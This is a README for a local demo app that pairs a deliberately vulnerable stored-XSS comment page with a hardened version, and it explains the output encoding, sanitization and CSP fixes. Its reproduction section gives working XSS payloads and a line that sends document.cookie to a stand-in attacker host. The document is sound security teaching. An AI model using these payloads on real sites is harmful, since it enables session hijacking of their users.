# Part A — Stored XSS in a Comment Section (demonstration + remediation)

A comment section that is deliberately vulnerable to **stored cross-site
scripting**, served side by side with a hardened version of the same feature.

Both pages read from the same comment store, so the difference you see is
purely the difference between unsafe and safe handling of that data.

| Page | Render sink | Sanitized on write | Security headers |
| --- | --- | --- | --- |
| `/vulnerable` | `innerHTML` | no | none |
| `/fixed` | `textContent` | yes (`sanitize-html`) | `helmet` + CSP |

---

## Run it

```bash
npm install
npm start
```

Then open <http://localhost:5000>.

Requires Node 18. Comments are held in an in-memory array so the demo needs no
database. `server.js` keeps storage behind three small functions
(`createComment`, `listComments`, `clearComments`); swapping the array for a
Mongoose model does not affect anything else in the file.

---

## Reproduce the attack

1. Open <http://localhost:5000/vulnerable>.
2. Paste this into the comment box and press **Post comment**:

   ```html
   <img src=x onerror="alert('XSS: ' + document.cookie)">
   ```

3. **An alert box appears** showing `XSS: session=demo-secret-session-value`.

The `<img>` fails to load, the browser fires `onerror`, and the handler — which
is attacker-authored markup that the server stored — runs with full access to
the page. It reads the session cookie, so this is not cosmetic: the same
technique exfiltrates that cookie to an attacker-controlled host with
`new Image().src = 'https://evil.example/?' + document.cookie`.

The attack is **stored**, not reflected: the payload lives in the comment
store. Reload the page, or open it in another browser, and it fires again
without any further attacker interaction. An admin viewing the comment list is
enough to compromise their session.

A second payload worth trying on `/vulnerable`:

```html
<svg/onload=alert(document.domain)>
```

---

## The fix

Three independent layers. Each one on its own already stops the payload.

### 1. Output encoding (`public/app.fixed.js`)

```js
body.textContent = comment.body; // markup renders as text, never parsed
```

`textContent` treats the value as an opaque string. The browser writes it to the
DOM as a text node, so `<img onerror=...>` appears on screen as visible
characters. This is the primary fix and it is not optional — the sink is where
the trust boundary actually is.

### 2. Sanitization on write (`server.js`, `sanitizeComment`)

```js
sanitizeHtml(text, {
  allowedTags: ['b', 'i', 'em', 'strong', 'code'],
  allowedAttributes: {}, // no attributes survive, so onerror/onclick cannot
  disallowedTagsMode: 'discard',
});
```

The fixed form posts to `/api/comments/safe`, which sanitizes before the comment
is stored. An allowlist is used rather than a blocklist, so tags nobody thought
of are removed by default.

### 3. `helmet` security headers + Content-Security-Policy (`server.js`, `fixedHeaders`)

```js
scriptSrc: ["'self'"],      // no 'unsafe-inline': injected <script> cannot run
scriptSrcAttr: ["'none'"],  // blocks onerror= / onclick= event handler attributes
styleSrc: ["'self'"],       // overrides helmet's 'unsafe-inline' default
connectSrc: ["'self'"],     // payload cannot exfiltrate to another origin
imgSrc: ["'self'", 'data:'],// nor beacon out via <img src=https://evil...>
objectSrc: ["'none'"],
baseUri: ["'self'"],
formAction: ["'self'"],
frameAncestors: ["'none'"],
```

`helmet` defaults are merged in, so the page also gets
`X-Content-Type-Options: nosniff`, `X-Frame-Options`, `Referrer-Policy`,
`Cross-Origin-Opener-Policy` and `Cross-Origin-Resource-Policy`.

Two deliberate deviations from the defaults are documented inline in
`server.js`:

- `upgradeInsecureRequests: null` — the default makes browsers upgrade
  `http://localhost:5000` to HTTPS, which breaks the demo.
- `strictTransportSecurity: false` — HSTS over plain HTTP is meaningless and can
  make the browser force `https://localhost`. Re-enable it when the app is
  served over TLS.

**The CSP is attached to the HTML document on purpose.** A
`Content-Security-Policy` header on a JSON API response protects nothing —
CSP is enforced by the browser against the document that loads the scripts.
That is why `helmet` is applied to the `/` and `/fixed` page routes rather than
globally with `app.use(helmet())`.

---

## Verify each layer independently

Headers are only present on the fixed document:

```bash
curl -sI http://localhost:5000/vulnerable | grep -i content-security-policy   # (no output)
curl -sI http://localhost:5000/fixed      | grep -i content-security-policy   # policy below
```

Sanitization removes the payload before it is stored:

```bash
curl -s -X POST http://localhost:5000/api/comments \
  -H 'Content-Type: application/json' \
  -d '{"author":"mallory","body":"<img src=x onerror=alert(1)>"}'
# body comes back verbatim: "<img src=x onerror=alert(1)>"

curl -s -X POST http://localhost:5000/api/comments/safe \
  -H 'Content-Type: application/json' \
  -d '{"author":"mallory","body":"<img src=x onerror=alert(1)>"}'
# body comes back as "": the disallowed tag was discarded
```

Isolate the render sink by temporarily changing `body.textContent` to
`body.innerHTML` in `public/app.fixed.js` and reloading `/fixed` while a raw
payload is in the store. The alert **still does not fire** — `script-src-attr
'none'` blocks the inline handler. That is defence in depth: one line of
regression does not turn back into an exploit.

Check the browser console on `/fixed` — a blocked payload is reported as a
CSP violation.

---

## Note on the original submission

The first version of this folder (`original-react/Comments.jsx`, kept for
reference) could not demonstrate the vulnerability. It rendered comments as a
React child (`{c.body}`), and React escapes text children, so the payload
appeared as literal text — the "vulnerable" version was already safe. It also
required two misspelled packages (`mongoos`, `helment`), so the server did not
start, and the CSP was mounted on the JSON API where it protects no document.

To reproduce stored XSS in the React form, the sink has to be
`dangerouslySetInnerHTML={{ __html: c.body }}`. The demo here uses plain DOM
code instead so it runs with no build step, but the vulnerability and the fix
are identical in either stack: the sink is what matters.

---

## Files

```
server.js                   Express app: API, page routes, helmet + CSP config
pages/index.html            Landing page linking both versions
pages/vulnerable.html       "Before" document — no CSP
pages/fixed.html            "After" document — CSP applied by the server (not inline)
public/app.vulnerable.js    Renders with innerHTML          <-- the bug
public/app.fixed.js         Renders with textContent        <-- the fix
public/style.css            External stylesheet (required by style-src 'self')
original-react/Comments.jsx The initial React attempt, kept for reference
```
